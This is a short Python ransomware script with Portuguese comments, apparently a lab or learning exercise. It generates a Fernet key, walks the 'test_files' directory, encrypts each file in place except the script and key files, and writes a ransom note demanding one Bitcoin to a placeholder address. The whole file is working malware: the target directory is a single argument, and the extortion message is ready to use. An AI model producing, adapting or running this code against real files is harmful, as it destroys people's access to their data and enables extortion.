from cryptography.fernet import Fernet
import os

#1 Gerar uma chave e salvá-la 
def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)

#2 Carregar a chave
def carregar_chave():
    return open("chave.key", "rb").read()

#3 Função para criptografar arquivos
def criptografar_arquivo(arquivo, chave):
    fernet = Fernet(chave)

    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_criptografados = fernet.encrypt(dados)

    with open(arquivo, "wb") as file:
        file.write(dados_criptografados)

#4 Encontrar e criptografar arquivos 
def encontrar_arquivo(diretorio):
    lista = []
    for raiz, pastas, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransoware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista




#5 Mensaagem de resgate
def criar_mensagem():
    with open("LEIA-ME.txt", "w") as mensagem:
        mensagem.write("Seus arquivos foram criptografados! Para recuperá-los, envie 1 Bitcoin para o endereço XXXXXX.\n")
        mensagem.write("Após o pagamento, enviaremos a chave de descriptografia.\n")
        mensagem.write("Aviso: Não tente descriptografar os arquivos por conta própria.\n")

#6 Execução do ransomware
def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivo("test_files")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)

    criar_mensagem()
    print("Todos os arquivos foram criptografados!")


main()
